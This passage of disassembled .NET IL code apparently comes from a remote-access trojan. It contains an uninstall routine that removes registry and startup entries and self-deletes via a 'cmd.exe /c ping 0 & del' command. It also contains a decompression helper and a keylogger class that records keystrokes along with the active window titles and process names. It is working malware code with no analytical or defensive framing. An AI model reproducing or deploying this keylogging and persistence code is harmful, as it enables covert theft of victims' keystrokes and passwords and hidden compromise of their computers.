      IL_00e0:  callvirt   instance class [mscorlib]Microsoft.Win32.RegistryKey [mscorlib]Microsoft.Win32.RegistryKey::OpenSubKey(string,
                                                                                                                                  bool)
      IL_00e5:  ldsfld     string j.OK::RG
      IL_00ea:  ldc.i4.0
      IL_00eb:  callvirt   instance void [mscorlib]Microsoft.Win32.RegistryKey::DeleteValue(string,
                                                                                            bool)
      IL_00f0:  nop
      IL_00f1:  leave.s    IL_0115

    }  // end .try
    catch [mscorlib]System.Exception 
    {
      IL_00f3:  dup
      IL_00f4:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_00f9:  stloc.s    exception7
      IL_00fb:  nop
      IL_00fc:  ldloc.s    exception7
      IL_00fe:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_0103:  nop
      IL_0104:  ldloc.s    exception7
      IL_0106:  stloc.s    exception2
      IL_0108:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_010d:  nop
      IL_010e:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_0113:  leave.s    IL_0115

    }  // end handler
    IL_0115:  nop
    .try
    {
      IL_0116:  nop
      IL_0117:  ldsfld     bool j.OK::HIDE_ME
      IL_011c:  stloc.s    V_11
      IL_011e:  ldloc.s    V_11
      IL_0120:  brfalse.s  IL_0149

      IL_0122:  ldsfld     string j.OK::DR
      IL_0127:  call       string [Microsoft.VisualBasic]Microsoft.VisualBasic.Interaction::Environ(string)
      IL_012c:  ldstr      "\\"
      IL_0131:  ldsfld     string j.OK::EXE
      IL_0136:  call       string [mscorlib]System.String::Concat(string,
                                                                  string,
                                                                  string)
      IL_013b:  ldc.i4     0x80
      IL_0140:  call       void [mscorlib]System.IO.File::SetAttributes(string,
                                                                        valuetype [mscorlib]System.IO.FileAttributes)
      IL_0145:  nop
      IL_0146:  nop
      IL_0147:  br.s       IL_014b

      IL_0149:  nop
      IL_014a:  nop
      IL_014b:  ldc.i4.7
      IL_014c:  call       string [mscorlib]System.Environment::GetFolderPath(valuetype [mscorlib]System.Environment/SpecialFolder)
      IL_0151:  ldstr      "\\"
      IL_0156:  ldsfld     string j.OK::RG
      IL_015b:  call       string [mscorlib]System.String::Concat(string,
                                                                  string,
                                                                  string)
      IL_0160:  call       string [mscorlib]System.IO.Path::GetFileNameWithoutExtension(string)
      IL_0165:  stloc.s    newRG
      IL_0167:  ldc.i4.7
      IL_0168:  call       string [mscorlib]System.Environment::GetFolderPath(valuetype [mscorlib]System.Environment/SpecialFolder)
      IL_016d:  ldstr      "\\"
      IL_0172:  ldloc.s    newRG
      IL_0174:  ldstr      ".url"
      IL_0179:  call       string [mscorlib]System.String::Concat(string,
                                                                  string,
                                                                  string,
                                                                  string)
      IL_017e:  call       void [mscorlib]System.IO.File::Delete(string)
      IL_0183:  nop
      IL_0184:  ldc.i4.7
      IL_0185:  call       string [mscorlib]System.Environment::GetFolderPath(valuetype [mscorlib]System.Environment/SpecialFolder)
      IL_018a:  ldstr      "\\"
      IL_018f:  ldsfld     string j.OK::RG
      IL_0194:  call       string [mscorlib]System.String::Concat(string,
                                                                  string,
                                                                  string)
      IL_0199:  call       void [mscorlib]System.IO.File::Delete(string)
      IL_019e:  nop
      IL_019f:  leave.s    IL_01c3

    }  // end .try
    catch [mscorlib]System.Exception 
    {
      IL_01a1:  dup
      IL_01a2:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_01a7:  stloc.s    exception9
      IL_01a9:  nop
      IL_01aa:  ldloc.s    exception9
      IL_01ac:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_01b1:  nop
      IL_01b2:  ldloc.s    exception9
      IL_01b4:  stloc.s    exception4
      IL_01b6:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_01bb:  nop
      IL_01bc:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_01c1:  leave.s    IL_01c3

    }  // end handler
    IL_01c3:  nop
    .try
    {
      IL_01c4:  nop
      IL_01c5:  ldsfld     class [Microsoft.VisualBasic]Microsoft.VisualBasic.Devices.Computer j.OK::F
      IL_01ca:  callvirt   instance class [Microsoft.VisualBasic]Microsoft.VisualBasic.MyServices.RegistryProxy [Microsoft.VisualBasic]Microsoft.VisualBasic.Devices.ServerComputer::get_Registry()
      IL_01cf:  callvirt   instance class [mscorlib]Microsoft.Win32.RegistryKey [Microsoft.VisualBasic]Microsoft.VisualBasic.MyServices.RegistryProxy::get_CurrentUser()
      IL_01d4:  ldstr      "Software"
      IL_01d9:  ldc.i4.1
      IL_01da:  callvirt   instance class [mscorlib]Microsoft.Win32.RegistryKey [mscorlib]Microsoft.Win32.RegistryKey::OpenSubKey(string,
                                                                                                                                  bool)
      IL_01df:  ldsfld     string j.OK::RG
      IL_01e4:  ldc.i4.0
      IL_01e5:  callvirt   instance void [mscorlib]Microsoft.Win32.RegistryKey::DeleteSubKey(string,
                                                                                             bool)
      IL_01ea:  nop
      IL_01eb:  leave.s    IL_020f

    }  // end .try
    catch [mscorlib]System.Exception 
    {
      IL_01ed:  dup
      IL_01ee:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_01f3:  stloc.s    exception10
      IL_01f5:  nop
      IL_01f6:  ldloc.s    exception10
      IL_01f8:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_01fd:  nop
      IL_01fe:  ldloc.s    exception10
      IL_0200:  stloc.s    exception5
      IL_0202:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_0207:  nop
      IL_0208:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_020d:  leave.s    IL_020f

    }  // end handler
    IL_020f:  nop
    .try
    {
      IL_0210:  nop
      IL_0211:  ldstr      "cmd.exe /c ping 0 -n 2 & del \""
      IL_0216:  ldsfld     class [mscorlib]System.IO.FileInfo j.OK::LO
      IL_021b:  callvirt   instance string [mscorlib]System.IO.FileSystemInfo::get_FullName()
      IL_0220:  ldstr      "\""
      IL_0225:  call       string [mscorlib]System.String::Concat(string,
                                                                  string,
                                                                  string)
      IL_022a:  ldc.i4.0
      IL_022b:  ldc.i4.0
      IL_022c:  ldc.i4.m1
      IL_022d:  call       int32 [Microsoft.VisualBasic]Microsoft.VisualBasic.Interaction::Shell(string,
                                                                                                 valuetype [Microsoft.VisualBasic]Microsoft.VisualBasic.AppWinStyle,
                                                                                                 bool,
                                                                                                 int32)
      IL_0232:  pop
      IL_0233:  leave.s    IL_0257

    }  // end .try
    catch [mscorlib]System.Exception 
    {
      IL_0235:  dup
      IL_0236:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_023b:  stloc.s    exception11
      IL_023d:  nop
      IL_023e:  ldloc.s    exception11
      IL_0240:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_0245:  nop
      IL_0246:  ldloc.s    exception11
      IL_0248:  stloc.s    exception6
      IL_024a:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_024f:  nop
      IL_0250:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_0255:  leave.s    IL_0257

    }  // end handler
    IL_0257:  nop
    IL_0258:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::EndApp()
    IL_025d:  nop
    IL_025e:  ret
  } // end of method OK::UNS

  .method public static uint8[]  ZIP(uint8[] B) cil managed
  {
    // Code size       117 (0x75)
    .maxstack  4
    .locals init ([0] uint8[] ZIP,
             [1] class [mscorlib]System.IO.MemoryStream stream2,
             [2] class [System]System.IO.Compression.GZipStream 'stream',
             [3] uint8[] buffer2,
             [4] int32 count,
             [5] uint8[] 'array')
    IL_0000:  nop
    IL_0001:  ldarg.0
    IL_0002:  newobj     instance void [mscorlib]System.IO.MemoryStream::.ctor(uint8[])
    IL_0007:  stloc.1
    IL_0008:  ldloc.1
    IL_0009:  ldc.i4.0
    IL_000a:  newobj     instance void [System]System.IO.Compression.GZipStream::.ctor(class [mscorlib]System.IO.Stream,
                                                                                       valuetype [System]System.IO.Compression.CompressionMode)
    IL_000f:  stloc.2
    IL_0010:  ldc.i4.4
    IL_0011:  newarr     [mscorlib]System.Byte
    IL_0016:  stloc.3
    IL_0017:  ldloc.1
    IL_0018:  ldloc.1
    IL_0019:  callvirt   instance int64 [mscorlib]System.IO.MemoryStream::get_Length()
    IL_001e:  ldc.i4.5
    IL_001f:  conv.i8
    IL_0020:  sub.ovf
    IL_0021:  callvirt   instance void [mscorlib]System.IO.MemoryStream::set_Position(int64)
    IL_0026:  nop
    IL_0027:  ldloc.1
    IL_0028:  ldloc.3
    IL_0029:  ldc.i4.0
    IL_002a:  ldc.i4.4
    IL_002b:  callvirt   instance int32 [mscorlib]System.IO.MemoryStream::Read(uint8[],
                                                                               int32,
                                                                               int32)
    IL_0030:  pop
    IL_0031:  ldloc.3
    IL_0032:  ldc.i4.0
    IL_0033:  call       int32 [mscorlib]System.BitConverter::ToInt32(uint8[],
                                                                      int32)
    IL_0038:  stloc.s    count
    IL_003a:  ldloc.1
    IL_003b:  ldc.i4.0
    IL_003c:  conv.i8
    IL_003d:  callvirt   instance void [mscorlib]System.IO.MemoryStream::set_Position(int64)
    IL_0042:  nop
    IL_0043:  ldloc.s    count
    IL_0045:  ldc.i4.1
    IL_0046:  sub.ovf
    IL_0047:  ldc.i4.1
    IL_0048:  add.ovf
    IL_0049:  ldc.i4.1
    IL_004a:  sub.ovf
    IL_004b:  ldc.i4.1
    IL_004c:  add.ovf
    IL_004d:  newarr     [mscorlib]System.Byte
    IL_0052:  stloc.s    'array'
    IL_0054:  ldloc.2
    IL_0055:  ldloc.s    'array'
    IL_0057:  ldc.i4.0
    IL_0058:  ldloc.s    count
    IL_005a:  callvirt   instance int32 [System]System.IO.Compression.GZipStream::Read(uint8[],
                                                                                       int32,
                                                                                       int32)
    IL_005f:  pop
    IL_0060:  ldloc.2
    IL_0061:  callvirt   instance void [mscorlib]System.IO.Stream::Dispose()
    IL_0066:  nop
    IL_0067:  ldloc.1
    IL_0068:  callvirt   instance void [mscorlib]System.IO.Stream::Dispose()
    IL_006d:  nop
    IL_006e:  ldloc.s    'array'
    IL_0070:  stloc.0
    IL_0071:  br.s       IL_0073

    IL_0073:  ldloc.0
    IL_0074:  ret
  } // end of method OK::ZIP

} // end of class j.OK

.class public auto ansi j.kl
       extends [mscorlib]System.Object
{
  .field private string LastAS
  .field private int32 LastAV
  .field private valuetype [System.Windows.Forms]System.Windows.Forms.Keys lastKey
  .field public string Logs
  .field public string vn
  .method public specialname rtspecialname 
          instance void  .ctor() cil managed
  {
    // Code size       37 (0x25)
    .maxstack  8
    IL_0000:  ldarg.0
    IL_0001:  call       instance void [mscorlib]System.Object::.ctor()
    IL_0006:  nop
    IL_0007:  ldarg.0
    IL_0008:  ldc.i4.0
    IL_0009:  stfld      valuetype [System.Windows.Forms]System.Windows.Forms.Keys j.kl::lastKey
    IL_000e:  ldarg.0
    IL_000f:  ldstr      ""
    IL_0014:  stfld      string j.kl::Logs
    IL_0019:  ldarg.0
    IL_001a:  ldstr      "[kl]"
    IL_001f:  stfld      string j.kl::vn
    IL_0024:  ret
  } // end of method kl::.ctor

  .method private instance string  AV() cil managed
  {
    // Code size       236 (0xec)
    .maxstack  5
    .locals init ([0] string AV,
             [1] int32 num,
             [2] native int foregroundWindow,
             [3] class [System]System.Diagnostics.Process processById,
             [4] bool V_4,
             [5] valuetype [mscorlib]System.DateTime V_5,
             [6] class [mscorlib]System.Exception exception1,
             [7] class [mscorlib]System.Exception exception)
    IL_0000:  nop
    .try
    {
      IL_0001:  nop
      IL_0002:  call       native int j.OK::GetForegroundWindow()
      IL_0007:  stloc.2
      IL_0008:  ldloc.2
      IL_0009:  ldloca.s   num
      IL_000b:  call       int32 j.kl::GetWindowThreadProcessId(native int,
                                                                int32&)
      IL_0010:  pop
      IL_0011:  ldloc.1
      IL_0012:  call       class [System]System.Diagnostics.Process [System]System.Diagnostics.Process::GetProcessById(int32)
      IL_0017:  stloc.3
      IL_0018:  ldloca.s   foregroundWindow
      IL_001a:  call       instance int32 [mscorlib]System.IntPtr::ToInt32()
      IL_001f:  ldarg.0
      IL_0020:  ldfld      int32 j.kl::LastAV
      IL_0025:  ceq
      IL_0027:  ldarg.0
      IL_0028:  ldfld      string j.kl::LastAS
      IL_002d:  ldloc.3
      IL_002e:  callvirt   instance string [System]System.Diagnostics.Process::get_MainWindowTitle()
      IL_0033:  ldc.i4.0
      IL_0034:  call       int32 [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Operators::CompareString(string,
                                                                                                                        string,
                                                                                                                        bool)
      IL_0039:  ldc.i4.0
      IL_003a:  ceq
      IL_003c:  and
      IL_003d:  ldloc.3
      IL_003e:  callvirt   instance string [System]System.Diagnostics.Process::get_MainWindowTitle()
      IL_0043:  callvirt   instance int32 [mscorlib]System.String::get_Length()
      IL_0048:  ldc.i4.0
      IL_0049:  ceq
      IL_004b:  or
      IL_004c:  ldc.i4.0
      IL_004d:  ceq
      IL_004f:  stloc.s    V_4
      IL_0051:  ldloc.s    V_4
      IL_0053:  brfalse.s  IL_00bc

      IL_0055:  ldarg.0
      IL_0056:  ldloca.s   foregroundWindow
      IL_0058:  call       instance int32 [mscorlib]System.IntPtr::ToInt32()
      IL_005d:  stfld      int32 j.kl::LastAV
      IL_0062:  ldarg.0
      IL_0063:  ldloc.3
      IL_0064:  callvirt   instance string [System]System.Diagnostics.Process::get_MainWindowTitle()
      IL_0069:  stfld      string j.kl::LastAS
      IL_006e:  ldc.i4.6
      IL_006f:  newarr     [mscorlib]System.String
      IL_0074:  dup
      IL_0075:  ldc.i4.0
      IL_0076:  ldstr      bytearray (0D 00 0A 00 01 00 ) 
      IL_007b:  stelem.ref
      IL_007c:  dup
      IL_007d:  ldc.i4.1
      IL_007e:  call       valuetype [mscorlib]System.DateTime [Microsoft.VisualBasic]Microsoft.VisualBasic.DateAndTime::get_Now()
      IL_0083:  stloc.s    V_5
      IL_0085:  ldloca.s   V_5
      IL_0087:  ldstr      "yy/MM/dd "
      IL_008c:  call       instance string [mscorlib]System.DateTime::ToString(string)
      IL_0091:  stelem.ref
      IL_0092:  dup
      IL_0093:  ldc.i4.2
      IL_0094:  ldloc.3
      IL_0095:  callvirt   instance string [System]System.Diagnostics.Process::get_ProcessName()
      IL_009a:  stelem.ref
      IL_009b:  dup
      IL_009c:  ldc.i4.3
      IL_009d:  ldstr      " "
      IL_00a2:  stelem.ref
      IL_00a3:  dup
      IL_00a4:  ldc.i4.4
      IL_00a5:  ldarg.0
      IL_00a6:  ldfld      string j.kl::LastAS
      IL_00ab:  stelem.ref
      IL_00ac:  dup
      IL_00ad:  ldc.i4.5
      IL_00ae:  ldstr      bytearray (01 00 0D 00 0A 00 ) 
      IL_00b3:  stelem.ref
      IL_00b4:  call       string [mscorlib]System.String::Concat(string[])
      IL_00b9:  stloc.0
      IL_00ba:  leave.s    IL_00ea

      IL_00bc:  nop
      IL_00bd:  leave.s    IL_00e1

    }  // end .try
    catch [mscorlib]System.Exception 
    {
      IL_00bf:  dup
      IL_00c0:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_00c5:  stloc.s    exception1
      IL_00c7:  nop
      IL_00c8:  ldloc.s    exception1
      IL_00ca:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_00cf:  nop
      IL_00d0:  ldloc.s    exception1
      IL_00d2:  stloc.s    exception
      IL_00d4:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_00d9:  nop
      IL_00da:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_00df:  leave.s    IL_00e1

    }  // end handler
    IL_00e1:  nop
    IL_00e2:  ldstr      ""
    IL_00e7:  stloc.0
    IL_00e8:  br.s       IL_00ea

    IL_00ea:  ldloc.0
    IL_00eb:  ret
  } // end of method kl::AV

  .method private instance string  Fix(valuetype [System.Windows.Forms]System.Windows.Forms.Keys k) cil managed
  {
    // Code size       475 (0x1db)
    .maxstack  3
    .locals init ([0] string Fix,
             [1] string str,
             [2] bool shiftKeyDown,
             [3] bool V_3,
             [4] bool V_4,
             [5] valuetype [System.Windows.Forms]System.Windows.Forms.Keys V_5,
             [6] bool V_6,
             [7] bool V_7,
             [8] class [mscorlib]System.Exception exception1,
             [9] class [mscorlib]System.Exception exception,
             [10] bool V_10,
             [11] char V_11)
    IL_0000:  nop
    IL_0001:  ldsfld     class [Microsoft.VisualBasic]Microsoft.VisualBasic.Devices.Computer j.OK::F
    IL_0006:  callvirt   instance class [Microsoft.VisualBasic]Microsoft.VisualBasic.Devices.Keyboard [Microsoft.VisualBasic]Microsoft.VisualBasic.Devices.Computer::get_Keyboard()
    IL_000b:  callvirt   instance bool [Microsoft.VisualBasic]Microsoft.VisualBasic.Devices.Keyboard::get_ShiftKeyDown()
    IL_0010:  stloc.2
    IL_0011:  ldsfld     class [Microsoft.VisualBasic]Microsoft.VisualBasic.Devices.Computer j.OK::F
    IL_0016:  callvirt   instance class [Microsoft.VisualBasic]Microsoft.VisualBasic.Devices.Keyboard [Microsoft.VisualBasic]Microsoft.VisualBasic.Devices.Computer::get_Keyboard()
    IL_001b:  callvirt   instance bool [Microsoft.VisualBasic]Microsoft.VisualBasic.Devices.Keyboard::get_CapsLock()
    IL_0020:  stloc.3
    IL_0021:  ldloc.3
    IL_0022:  brfalse.s  IL_0035

    IL_0024:  ldloc.2
    IL_0025:  stloc.s    V_4
    IL_0027:  ldloc.s    V_4
    IL_0029:  brfalse.s  IL_0030

    IL_002b:  ldc.i4.0
    IL_002c:  stloc.2
    IL_002d:  nop
    IL_002e:  br.s       IL_0034

    IL_0030:  nop
    IL_0031:  ldc.i4.1
    IL_0032:  stloc.2
    IL_0033:  nop
    IL_0034:  nop
    IL_0035:  nop
    .try
    {
      IL_0036:  nop
      IL_0037:  nop
      IL_0038:  ldarg.1
      IL_0039:  stloc.s    V_5
      IL_003b:  ldloc.s    V_5
      IL_003d:  ldc.i4.s   35
      IL_003f:  bgt.s      IL_008d

      IL_0041:  ldloc.s    V_5
      IL_0043:  ldc.i4.s   13
      IL_0045:  bgt.s      IL_006a

      IL_0047:  ldloc.s    V_5
      IL_0049:  ldc.i4.8
      IL_004a:  beq        IL_00da

      IL_004f:  br.s       IL_0051

      IL_0051:  ldloc.s    V_5
      IL_0053:  ldc.i4.s   9
      IL_0055:  beq        IL_0143

      IL_005a:  br.s       IL_005c

      IL_005c:  ldloc.s    V_5
      IL_005e:  ldc.i4.s   13
      IL_0060:  beq        IL_0115

      IL_0065:  br         IL_014f

      IL_006a:  ldloc.s    V_5
      IL_006c:  ldc.i4.s   16
      IL_006e:  sub
      IL_006f:  ldc.i4.1
      IL_0070:  ble.un     IL_00fd

      IL_0075:  br.s       IL_0077

      IL_0077:  ldloc.s    V_5
      IL_0079:  ldc.i4.s   32
      IL_007b:  beq        IL_0109

      IL_0080:  br.s       IL_0082

      IL_0082:  ldloc.s    V_5
      IL_0084:  ldc.i4.s   35
      IL_0086:  beq.s      IL_00fd

      IL_0088:  br         IL_014f

      IL_008d:  ldloc.s    V_5
      IL_008f:  ldc.i4     0xa3
      IL_0094:  bgt.s      IL_00b9

      IL_0096:  ldloc.s    V_5
      IL_0098:  ldc.i4.s   46
      IL_009a:  beq.s      IL_00da

      IL_009c:  br.s       IL_009e

      IL_009e:  ldloc.s    V_5
      IL_00a0:  ldc.i4.s   112
      IL_00a2:  sub
      IL_00a3:  ldc.i4.s   11
      IL_00a5:  ble.un.s   IL_00fd

      IL_00a7:  br.s       IL_00a9

      IL_00a9:  ldloc.s    V_5
      IL_00ab:  ldc.i4     0xa0
      IL_00b0:  sub
      IL_00b1:  ldc.i4.3
      IL_00b2:  ble.un.s   IL_00fd

      IL_00b4:  br         IL_014f

      IL_00b9:  ldloc.s    V_5
      IL_00bb:  ldc.i4     0x10000
      IL_00c0:  beq.s      IL_00fd

      IL_00c2:  br.s       IL_00c4

      IL_00c4:  ldloc.s    V_5
      IL_00c6:  ldc.i4     0x20000
      IL_00cb:  beq.s      IL_00fd

      IL_00cd:  br.s       IL_00cf

      IL_00cf:  ldloc.s    V_5
      IL_00d1:  ldc.i4     0x40000
      IL_00d6:  beq.s      IL_00fd

      IL_00d8:  br.s       IL_014f

      IL_00da:  nop
      IL_00db:  ldstr      "["
      IL_00e0:  ldarga.s   k
      IL_00e2:  constrained. [System.Windows.Forms]System.Windows.Forms.Keys
      IL_00e8:  callvirt   instance string [mscorlib]System.Enum::ToString()
      IL_00ed:  ldstr      "]"
      IL_00f2:  call       string [mscorlib]System.String::Concat(string,
                                                                  string,
                                                                  string)
      IL_00f7:  stloc.0
      IL_00f8:  leave      IL_01d9

      IL_00fd:  nop
      IL_00fe:  ldstr      ""
      IL_0103:  stloc.0
      IL_0104:  leave      IL_01d9

      IL_0109:  nop
      IL_010a:  ldstr      " "
      IL_010f:  stloc.0
      IL_0110:  leave      IL_01d9

      IL_0115:  nop
      IL_0116:  ldarg.0
      IL_0117:  ldfld      string j.kl::Logs
      IL_011c:  ldstr      "[ENTER]\r\n"
      IL_0121:  callvirt   instance bool [mscorlib]System.String::EndsWith(string)
      IL_0126:  stloc.s    V_6
      IL_0128:  ldloc.s    V_6
      IL_012a:  brfalse.s  IL_0137

      IL_012c:  ldstr      ""
      IL_0131:  stloc.0
      IL_0132:  leave      IL_01d9

      IL_0137:  nop
      IL_0138:  ldstr      "[ENTER]\r\n"
      IL_013d:  stloc.0
      IL_013e:  leave      IL_01d9

      IL_0143:  nop
      IL_0144:  ldstr      "[TAP]\r\n"
      IL_0149:  stloc.0
      IL_014a:  leave      IL_01d9

      IL_014f:  nop
      IL_0150:  ldloc.2
      IL_0151:  stloc.s    V_7
      IL_0153:  ldloc.s    V_7
      IL_0155:  brfalse.s  IL_0166

      IL_0157:  ldarg.1
      IL_0158:  conv.ovf.u4
      IL_0159:  call       string j.kl::VKCodeToUnicode(uint32)
      IL_015e:  callvirt   instance string [mscorlib]System.String::ToUpper()
      IL_0163:  stloc.0
      IL_0164:  leave.s    IL_01d9

      IL_0166:  nop
      IL_0167:  ldarg.1
      IL_0168:  conv.ovf.u4
      IL_0169:  call       string j.kl::VKCodeToUnicode(uint32)
      IL_016e:  stloc.1
      IL_016f:  leave.s    IL_01d4

    }  // end .try
    catch [mscorlib]System.Exception 
    {
      IL_0171:  dup
      IL_0172:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_0177:  stloc.s    exception1
      IL_0179:  nop
      IL_017a:  ldloc.s    exception1
      IL_017c:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_0181:  nop
      IL_0182:  ldloc.s    exception1
      IL_0184:  stloc.s    exception
      IL_0186:  ldloc.2
      IL_0187:  stloc.s    V_10
      IL_0189:  ldloc.s    V_10
      IL_018b:  brfalse.s  IL_01b1

      IL_018d:  ldarg.1
      IL_018e:  call       char [Microsoft.VisualBasic]Microsoft.VisualBasic.Strings::ChrW(int32)
      IL_0193:  stloc.s    V_11
      IL_0195:  ldloca.s   V_11
      IL_0197:  call       instance string [mscorlib]System.Char::ToString()
      IL_019c:  callvirt   instance string [mscorlib]System.String::ToUpper()
      IL_01a1:  stloc.1
      IL_01a2:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_01a7:  nop
      IL_01a8:  ldloc.1
      IL_01a9:  stloc.0
      IL_01aa:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_01af:  leave.s    IL_01d9

      IL_01b1:  nop
      IL_01b2:  ldarg.1
      IL_01b3:  call       char [Microsoft.VisualBasic]Microsoft.VisualBasic.Strings::ChrW(int32)
      IL_01b8:  stloc.s    V_11
      IL_01ba:  ldloca.s   V_11
      IL_01bc:  call       instance string [mscorlib]System.Char::ToString()
      IL_01c1:  callvirt   instance string [mscorlib]System.String::ToLower()
      IL_01c6:  stloc.1
      IL_01c7:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_01cc:  nop
      IL_01cd:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_01d2:  leave.s    IL_01d4

    }  // end handler
    IL_01d4:  nop
    IL_01d5:  ldloc.1
    IL_01d6:  stloc.0
    IL_01d7:  br.s       IL_01d9

    IL_01d9:  ldloc.0
    IL_01da:  ret
  } // end of method kl::Fix

  .method private static pinvokeimpl("user32" nomangle ansi lasterr winapi) 
          int16  GetAsyncKeyState(int32 a) cil managed preservesig
  {
  }
  .method private static pinvokeimpl("user32" nomangle ansi lasterr winapi) 
          int32  GetKeyboardLayout(int32 a) cil managed preservesig
  {
  }
  .method private static pinvokeimpl("user32.dll" winapi) 
          bool  GetKeyboardState(uint8[] a) cil managed preservesig
  {
  }
  .method private static pinvokeimpl("user32.dll" nomangle ansi lasterr winapi) 
          int32  GetWindowThreadProcessId(native int a,
                                          int32& b) cil managed preservesig
  {
  }
  .method private static pinvokeimpl("user32.dll" winapi) 
          uint32  MapVirtualKey(uint32 a,
                                uint32 b) cil managed preservesig
  {
  }
  .method private static pinvokeimpl("user32.dll" winapi) 
          int32  ToUnicodeEx(uint32 a,
                             uint32 b,
                             uint8[] c,
                             [out] class [mscorlib]System.Text.StringBuilder  marshal( lpwstr) d,
                             int32 e,
                             uint32 f,
                             native int g) cil managed preservesig
  {
  }
  .method private static string  VKCodeToUnicode(uint32 a) cil managed
  {
    // Code size       158 (0x9e)
    .maxstack  7
    .locals init ([0] string VKCodeToUnicode,
             [1] class [mscorlib]System.Text.StringBuilder d,
             [2] uint8[] buffer,
             [3] uint32 b,
             [4] int32 num3,
             [5] native int keyboardLayout,
             [6] bool V_6,
             [7] class [mscorlib]System.Exception exception1,
             [8] class [mscorlib]System.Exception exception,
             [9] valuetype [System.Windows.Forms]System.Windows.Forms.Keys V_9)
    IL_0000:  nop
    .try
    {
      IL_0001:  nop
      IL_0002:  newobj     instance void [mscorlib]System.Text.StringBuilder::.ctor()
      IL_0007:  stloc.1
      IL_0008:  ldc.i4     0xff
      IL_000d:  newarr     [mscorlib]System.Byte
      IL_0012:  stloc.2
      IL_0013:  ldloc.2
      IL_0014:  call       bool j.kl::GetKeyboardState(uint8[])
      IL_0019:  ldc.i4.0
      IL_001a:  ceq
      IL_001c:  stloc.s    V_6
      IL_001e:  ldloc.s    V_6
      IL_0020:  brfalse.s  IL_002a

      IL_0022:  ldstr      ""
      IL_0027:  stloc.0
      IL_0028:  leave.s    IL_009c

      IL_002a:  nop
      IL_002b:  ldarg.0
      IL_002c:  ldc.i4.0
      IL_002d:  call       uint32 j.kl::MapVirtualKey(uint32,
                                                      uint32)
      IL_0032:  stloc.3
      IL_0033:  ldc.i4.0
      IL_0034:  stloc.s    num3
      IL_0036:  call       native int j.OK::GetForegroundWindow()
      IL_003b:  ldloca.s   num3
      IL_003d:  call       int32 j.kl::GetWindowThreadProcessId(native int,
                                                                int32&)
      IL_0042:  call       int32 j.kl::GetKeyboardLayout(int32)
      IL_0047:  call       native int [mscorlib]System.IntPtr::op_Explicit(int32)
      IL_004c:  stloc.s    keyboardLayout
      IL_004e:  ldarg.0
      IL_004f:  ldloc.3
      IL_0050:  ldloc.2
      IL_0051:  ldloc.1
      IL_0052:  ldc.i4.5
      IL_0053:  ldc.i4.0
      IL_0054:  ldloc.s    keyboardLayout
      IL_0056:  call       int32 j.kl::ToUnicodeEx(uint32,
                                                   uint32,
                                                   uint8[],
                                                   class [mscorlib]System.Text.StringBuilder,
                                                   int32,
                                                   uint32,
                                                   native int)
      IL_005b:  pop
      IL_005c:  ldloc.1
      IL_005d:  callvirt   instance string [mscorlib]System.Text.StringBuilder::ToString()
      IL_0062:  stloc.0
      IL_0063:  leave.s    IL_009c

    }  // end .try
    catch [mscorlib]System.Exception 
    {
      IL_0065:  dup
      IL_0066:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_006b:  stloc.s    exception1
      IL_006d:  nop
      IL_006e:  ldloc.s    exception1
      IL_0070:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_0075:  nop
      IL_0076:  ldloc.s    exception1
